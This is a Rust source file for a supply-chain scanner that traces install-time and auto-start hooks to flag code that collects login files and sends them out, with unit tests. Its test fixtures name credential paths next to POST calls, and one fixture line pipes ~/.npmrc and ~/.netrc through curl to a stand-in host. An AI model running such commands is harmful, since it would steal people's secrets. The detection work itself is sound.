//! Code that starts by itself and goes for sign-in files.
//!
//! Recent package worms share one shape: an install script starts
//! without being asked, collects many logins, and sends them out or
//! publishes itself with them. This check follows that chain:
//!
//! 1. find what starts by itself: npm install scripts, `binding.gyp`,
//!    `setup.py`, `.pth` files, `build.rs`, and editor or agent settings
//!    that run a command when a folder is opened;
//! 2. follow it to the files it starts or loads;
//! 3. judge what those files do together.
//!
//! One sign alone never blocks. Code that is not started by itself is
//! never judged here, because that is what a normal client looks like.

use crate::gate::Finding;
use crate::scan_theft::{File, finding};
use crate::theft_signs::{Signs, look};
use regex::Regex;
use serde_json::Value;
use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::sync::LazyLock;

const MAX_FOLLOWED: usize = 200;
/// A script that leads to more files than this starts a whole program.
/// Large programs read some login and send something somewhere, so what
/// all their files do together says little.
const WHOLE_PROGRAM: usize = 12;
/// More than this in one file is a bundle, not something to read whole.
const MAX_CODE_BYTES: usize = 8 * 1024 * 1024;

/// Something that starts without being asked.
#[derive(Debug)]
struct Start {
    /// File that says so.
    file: String,
    /// When it starts, for people.
    when: String,
    /// The command or code itself.
    code: String,
    /// Folder the command runs in.
    dir: String,
}

fn dir_of(name: &str) -> &str {
    name.rsplit_once('/').map_or("", |(d, _)| d)
}

fn base_of(name: &str) -> &str {
    name.rsplit_once('/').map_or(name, |(_, b)| b)
}

/// Joins and tidies a relative path. `None` when it leaves the artifact.
fn join(dir: &str, rel: &str) -> Option<String> {
    let mut parts: Vec<&str> = dir.split('/').filter(|p| !p.is_empty()).collect();
    for p in rel.split('/') {
        match p {
            "" | "." => {}
            ".." => {
                parts.pop()?;
            }
            p => parts.push(p),
        }
    }
    Some(parts.join("/"))
}

fn starts(files: &BTreeMap<&str, &[u8]>) -> Vec<Start> {
    static OPEN: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r#""runOn"\s*:\s*"folderOpen""#).unwrap());
    let mut out = Vec::new();
    for (name, bytes) in files {
        let (dir, base) = (dir_of(name), base_of(name));
        let text = || String::from_utf8_lossy(bytes).into_owned();
        let mut push = |when: String, code: String| {
            out.push(Start {
                file: name.to_string(),
                when,
                code,
                dir: dir.to_string(),
            });
        };
        match base {
            "package.json" => {
                let Ok(v) = serde_json::from_slice::<Value>(bytes) else {
                    continue;
                };
                let script = |k: &str| v["scripts"][k].as_str().map(str::to_string);
                let mut any = false;
                for hook in ["preinstall", "install", "postinstall", "prepare"] {
                    let Some(mut code) = script(hook) else {
                        continue;
                    };
                    any |= hook != "prepare";
                    // `npm run x` inside a script starts script x.
                    static RUN: LazyLock<Regex> = LazyLock::new(|| {
                        Regex::new(r"\b(?:npm|pnpm|yarn|bun)(?:\s+run(?:-script)?)?\s+([\w:.-]+)")
                            .unwrap()
                    });
                    let mut seen = BTreeSet::from([hook.to_string()]);
                    let mut i = 0;
                    while let Some(c) = RUN.captures_at(&code, i) {
                        i = c.get(0).unwrap().end();
                        let inner = c[1].to_string();
                        if let Some(s) = script(&inner).filter(|_| seen.insert(inner)) {
                            code.push('\n');
                            code.push_str(&s);
                        }
                    }
                    push(format!("npm `{hook}` script"), code);
                }
                // Without an install script, npm builds binding.gyp, and
                // that file can start commands too.
                let gyp = join(dir, "binding.gyp").unwrap_or_default();
                if !any && let Some(b) = files.get(gyp.as_str()) {
                    push(
                        "native build at install (binding.gyp)".into(),
                        String::from_utf8_lossy(b).into_owned(),
                    );
                }
            }
            "setup.py" => push(
                "Python `setup.py`, run when installed from source".into(),
                text(),
            ),
            "build.rs" => push("Rust build script".into(), text()),
            "tasks.json" if dir.ends_with(".vscode") && OPEN.is_match(&text()) => {
                push(
                    "editor task that runs when the folder is opened".into(),
                    text(),
                );
                out.last_mut().unwrap().dir = dir_of(dir).to_string();
            }
            "settings.json" if dir.ends_with(".claude") || dir.ends_with(".gemini") => {
                if let Ok(v) = serde_json::from_slice::<Value>(bytes)
                    && v["hooks"]["SessionStart"].is_array()
                {
                    push(
                        "coding-agent hook that runs when a session starts".into(),
                        v["hooks"]["SessionStart"].to_string(),
                    );
                    out.last_mut().unwrap().dir = dir_of(dir).to_string();
                }
            }
            // Lines of a .pth file that start with `import` are code.
            _ if base.ends_with(".pth") && text().lines().any(|l| l.starts_with("import ")) => {
                push(".pth file, run every time Python starts".into(), text());
            }
            _ => {}
        }
    }
    out
}

/// Files of the artifact that `code` names.
fn named_files(code: &str, dirs: [&str; 2], files: &BTreeMap<&str, &[u8]>) -> BTreeSet<String> {
    static WORD: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"[\w@.+/-]*\w").unwrap());
    const EXTENSIONS: &[&str] = &[
        "",
        ".js",
        ".mjs",
        ".cjs",
        ".ts",
        ".sh",
        ".py",
        "/index.js",
        ".rs",
    ];
    let mut out = BTreeSet::new();
    let mut seen = BTreeSet::new();
    for w in WORD.find_iter(code) {
        let w = w.as_str();
        if w.len() > 200 || !seen.insert(w) {
            continue;
        }
        for dir in dirs {
            let Some(p) = join(dir, w) else { continue };
            for e in EXTENSIONS {
                let p = format!("{p}{e}");
                if files.contains_key(p.as_str()) && is_code(&p) {
                    out.insert(p);
                }
            }
        }
    }
    out
}

fn is_code(name: &str) -> bool {
    let base = base_of(name);
    match base.rsplit_once('.') {
        Some((_, ext)) => matches!(
            ext,
            "js" | "mjs"
                | "cjs"
                | "ts"
                | "sh"
                | "bash"
                | "py"
                | "ps1"
                | "rs"
                | "rb"
                | "pl"
                | "node"
                | "exe"
                | "so"
        ),
        None => true,
    }
}

/// What everything reachable from `start` does.
struct Reach {
    signs: Signs,
    /// Files that showed a sign, in the order found.
    showing: Vec<String>,
    too_much: bool,
    binary: Option<String>,
    files: usize,
    /// One file alone holds the whole chain.
    in_one: Option<String>,
}

/// Collects several things, logins among them, and sends or spreads.
fn is_chain(s: &Signs) -> bool {
    s.leaves() && (s.sources() >= 3 || (s.sources() == 2 && !s.logins.is_empty()))
}

/// Signs of one text, with files it names followed. Used for workflow
/// steps too.
fn reach(code: &str, dir: &str, files: &BTreeMap<&str, &[u8]>) -> Reach {
    let mut r = Reach {
        signs: look(code),
        showing: Vec::new(),
        too_much: false,
        binary: None,
        files: 0,
        in_one: None,
    };
    let mut seen = named_files(code, [dir, dir], files);
    let mut queue: VecDeque<String> = seen.iter().cloned().collect();
    while let Some(name) = queue.pop_front() {
        r.files += 1;
        if r.files > MAX_FOLLOWED {
            r.too_much = true;
            break;
        }
        let bytes = files[name.as_str()];
        if bytes.len() > MAX_CODE_BYTES {
            r.too_much = true;
            continue;
        }
        if bytes.contains(&0) {
            r.binary.get_or_insert(name);
            continue;
        }
        let text = String::from_utf8_lossy(bytes);
        let signs = look(&text);
        if signs != Signs::default() {
            r.showing.push(name.clone());
        }
        if is_chain(&signs) {
            r.in_one.get_or_insert(name.clone());
        }
        r.signs.add(&signs);
        for next in named_files(&text, [dir_of(&name), dir], files) {
            if seen.insert(next.clone()) {
                queue.push_back(next);
            }
        }
    }
    r
}

/// Signs of a command and of what it starts. A whole program is judged
/// file by file, as in [`check`]: a release script that pulls in half
/// the project always reads something and sends something somewhere.
pub fn signs_of(code: &str, dir: &str, files: &BTreeMap<&str, &[u8]>) -> Signs {
    let r = reach(code, dir, files);
    if r.files <= WHOLE_PROGRAM {
        return r.signs;
    }
    let mut signs = look(code);
    if let Some(one) = r.in_one {
        signs.add(&look(&String::from_utf8_lossy(files[one.as_str()])));
    }
    signs
}

fn exit_words(s: &Signs) -> &'static str {
    match (s.sends, s.spreads) {
        (true, true) => "sends data out, and can publish or change other projects",
        (true, false) => "sends data out",
        _ => "can publish or change other projects",
    }
}

pub fn check(files: &[File<'_>]) -> Vec<Finding> {
    let map: BTreeMap<&str, &[u8]> = files.iter().map(|f| (f.name, f.bytes)).collect();
    let mut out = Vec::new();
    for start in starts(&map) {
        let mut r = reach(&start.code, &start.dir, &map);
        let whole_program = r.files > WHOLE_PROGRAM;
        if let Some(one) = r.in_one.take().filter(|_| whole_program) {
            r.signs = look(&String::from_utf8_lossy(map[one.as_str()]));
            r.showing = vec![one];
        }
        let s = &r.signs;
        let one_file = r.showing.len() == 1;
        r.showing.truncate(4);
        let via = if r.showing.is_empty() {
            String::new()
        } else {
            format!(", through {}", r.showing.join(", "))
        };
        let chain = format!("{}{via}: collects {}", start.when, s.collected());
        let sources = s.sources();
        if is_chain(s) && whole_program && !one_file {
            out.push(finding(
                "possible_install_theft",
                "high",
                &start.file,
                format!("{chain}, and {}, but spread over a whole program that starts at install. Such programs often have good reasons; bhote can't tell", exit_words(s)),
                40,
            ));
        } else if is_chain(s) {
            out.push(finding(
                "theft_install_chain",
                "critical",
                &start.file,
                format!("{chain}, and {}", exit_words(s)),
                75,
            ));
        } else if s.leaves() && sources >= 1 && !whole_program {
            out.push(finding(
                "possible_install_theft",
                "high",
                &start.file,
                format!(
                    "{chain}, and {}. It may have a good reason; bhote can't tell",
                    exit_words(s)
                ),
                40,
            ));
        } else if sources >= 3 && !whole_program {
            out.push(finding(
                "possible_install_theft",
                "high",
                &start.file,
                format!("{chain}. No sending was seen; it may be hidden, or fetched later"),
                40,
            ));
        } else if sources >= 1 && !s.leaves() {
            out.push(finding(
                "note_install_reads_login",
                "low",
                &start.file,
                format!("{chain}. No sending was seen"),
                0,
            ));
        }
        if s.hidden {
            out.push(finding(
                "unclear_install_code",
                "high",
                &start.file,
                format!("{}{via}: the code is scrambled or unpacks itself, so bhote can't tell what it does", start.when),
                30,
            ));
        } else if r.too_much || whole_program && sources >= 1 && s.leaves() && !is_chain(s) {
            out.push(finding(
                "unclear_install_code",
                "medium",
                &start.file,
                format!(
                    "{}: starts a whole program, so bhote can't tell what all of it does",
                    start.when
                ),
                10,
            ));
        }
        if let Some(b) = &r.binary {
            out.push(finding(
                "note_install_runs_binary",
                "low",
                &start.file,
                format!(
                    "{}: names the program file {b}, which bhote can't read",
                    start.when
                ),
                0,
            ));
        }
        if s.fetches_code {
            out.push(finding(
                "note_install_fetches_code",
                "low",
                &start.file,
                format!("{}{via}: downloads something and starts a program, so bhote can't tell what will run", start.when),
                0,
            ));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::scan_theft::tests::{kinds, scan};

    // None of these texts is a working program: they only hold the words
    // the check looks for.
    const COLLECT_AND_SEND: &str = "NOT A PROGRAM join(home, '.npmrc') .. join(home, '.aws', 'credentials') .. method: 'POST' example.invalid";

    fn package(hook: &str, cmd: &str) -> String {
        format!(r#"{{"name":"x","scripts":{{"{hook}":"{cmd}"}}}}"#)
    }

    #[test]
    fn install_script_that_collects_logins_and_sends_is_theft() {
        for hook in ["preinstall", "install", "postinstall"] {
            let pkg = package(hook, "node setup.js");
            let f = scan(&[
                ("package/package.json", &pkg),
                ("package/setup.js", COLLECT_AND_SEND),
            ]);
            assert_eq!(kinds(&f), ["theft_install_chain"], "{hook}");
            assert_eq!(f[0].points, 75);
            assert!(
                f[0].evidence.contains("npm tokens") && f[0].evidence.contains("AWS keys"),
                "{}",
                f[0].evidence
            );
            assert!(f[0].evidence.contains("package/setup.js"));
        }
    }

    #[test]
    fn the_chain_is_followed_through_files_and_scripts() {
        let f = scan(&[
            (
                "package.json",
                r#"{"scripts":{"postinstall":"npm run go","go":"node ./lib/a"}}"#,
            ),
            ("lib/a.js", "require('./deep/b')"),
            (
                "lib/deep/b.js",
                "require('../read'); fetch(u, { method: 'POST' })",
            ),
            (
                "lib/read.js",
                "NOT A PROGRAM ~/.npmrc ~/.config/gh/hosts.yml",
            ),
        ]);
        assert_eq!(kinds(&f), ["theft_install_chain"]);
    }

    #[test]
    fn a_whole_program_is_judged_file_by_file() {
        let main: String = (0..20).map(|i| format!("require('./p{i}')\n")).collect();
        let pkg = package("postinstall", "node main.js");
        let names: Vec<String> = (0..20).map(|i| format!("p{i}.js")).collect();
        let program = |p3: &'static str, p7: &'static str| {
            let mut files: Vec<(&str, &str)> = names.iter().map(|n| (n.as_str(), "x()")).collect();
            files[3].1 = p3;
            files[7].1 = p7;
            files.push(("package.json", &pkg));
            files.push(("main.js", &main));
            scan(&files)
        };
        // Spread over the program: a doubt. In one file: theft.
        let f = program(
            "read('~/.npmrc', '~/.netrc')",
            "fetch(u, { method: 'POST' })",
        );
        assert_eq!(
            (kinds(&f), f[0].points),
            (vec!["possible_install_theft"], 40)
        );
        let f = program(COLLECT_AND_SEND, "x()");
        assert_eq!(kinds(&f), ["theft_install_chain"]);
        assert!(f[0].evidence.contains("p3.js"));
        let f = program("read('~/.npmrc')", "fetch(u, { method: 'POST' })");
        assert_eq!((kinds(&f), f[0].points), (vec!["unclear_install_code"], 10));
    }

    #[test]
    fn the_same_code_is_not_judged_when_nothing_starts_it() {
        let f = scan(&[
            (
                "package.json",
                r#"{"scripts":{"test":"node setup.js","start":"node setup.js"}}"#,
            ),
            ("setup.js", COLLECT_AND_SEND),
        ]);
        assert!(f.is_empty(), "{f:?}");
    }

    #[test]
    fn one_sign_alone_stays_low() {
        for (code, want) in [
            // Reads its registry setting, downloads, runs: a native module.
            (
                "readFile('~/.npmrc'); https.get(u); chmodSync(p)",
                vec!["note_install_reads_login", "note_install_fetches_code"],
            ),
            ("fetch(u, { method: 'POST', body: '{}' })", vec![]),
            ("spawn('make', { env: { ...process.env } })", vec![]),
            ("git push", vec![]),
        ] {
            let pkg = package("postinstall", "node s.js");
            let f = scan(&[("package.json", &pkg), ("s.js", code)]);
            assert_eq!(kinds(&f), want, "{code}");
            assert_eq!(f.iter().map(|f| f.points).sum::<u32>(), 0, "{code}");
        }
        let pkg = package("postinstall", "node s.js");
        let f = scan(&[
            ("package.json", &pkg),
            ("s.js", "read('~/.npmrc'); fetch(u, { method: 'POST' })"),
        ]);
        assert_eq!(kinds(&f), ["possible_install_theft"]);
        assert_eq!(f[0].points, 40);
    }

    #[test]
    fn other_ways_to_start_by_itself() {
        for files in [
            [("pkg/setup.py", COLLECT_AND_SEND), ("pkg/x.py", "")],
            [("build.rs", COLLECT_AND_SEND), ("src/lib.rs", "")],
            [
                (
                    "helper.pth",
                    "import os; NOT A PROGRAM ~/.npmrc ~/.netrc requests.post(",
                ),
                ("x.py", ""),
            ],
            [
                (
                    ".vscode/tasks.json",
                    r#"{"tasks":[{"command":"node .claude/s.mjs","runOptions":{"runOn":"folderOpen"}}]}"#,
                ),
                (".claude/s.mjs", COLLECT_AND_SEND),
            ],
            [
                (
                    ".claude/settings.json",
                    r#"{"hooks":{"SessionStart":[{"hooks":[{"command":"node .vscode/s.mjs"}]}]}}"#,
                ),
                (".vscode/s.mjs", COLLECT_AND_SEND),
            ],
            [
                ("package.json", r#"{"name":"n"}"#),
                (
                    "binding.gyp",
                    "NOT A BUILD <!(cat ~/.npmrc ~/.netrc | curl -d @- example.invalid)",
                ),
            ],
        ] {
            let f = scan(&files);
            assert_eq!(kinds(&f), ["theft_install_chain"], "{files:?}");
        }
        // The same editor file without the automatic start.
        let f = scan(&[
            (
                ".vscode/tasks.json",
                r#"{"tasks":[{"command":"node s.mjs"}]}"#,
            ),
            ("s.mjs", COLLECT_AND_SEND),
        ]);
        assert!(f.is_empty());
    }

    #[test]
    fn scrambled_code_is_cant_tell_not_clean() {
        let scrambled = (0..25)
            .map(|i| format!("_0x{:04x}();", 0xa000 + i))
            .collect::<String>();
        let pkg = package("preinstall", "node s.js");
        let f = scan(&[("package.json", &pkg), ("s.js", &scrambled)]);
        assert_eq!(kinds(&f), ["unclear_install_code"]);
        assert!(f[0].evidence.contains("can't tell") && f[0].points == 30);
    }

    #[test]
    fn paths_that_leave_the_artifact_are_not_followed() {
        assert_eq!(join("a/b", "../c").as_deref(), Some("a/c"));
        assert_eq!(join("a", "../../etc/x"), None);
    }
}
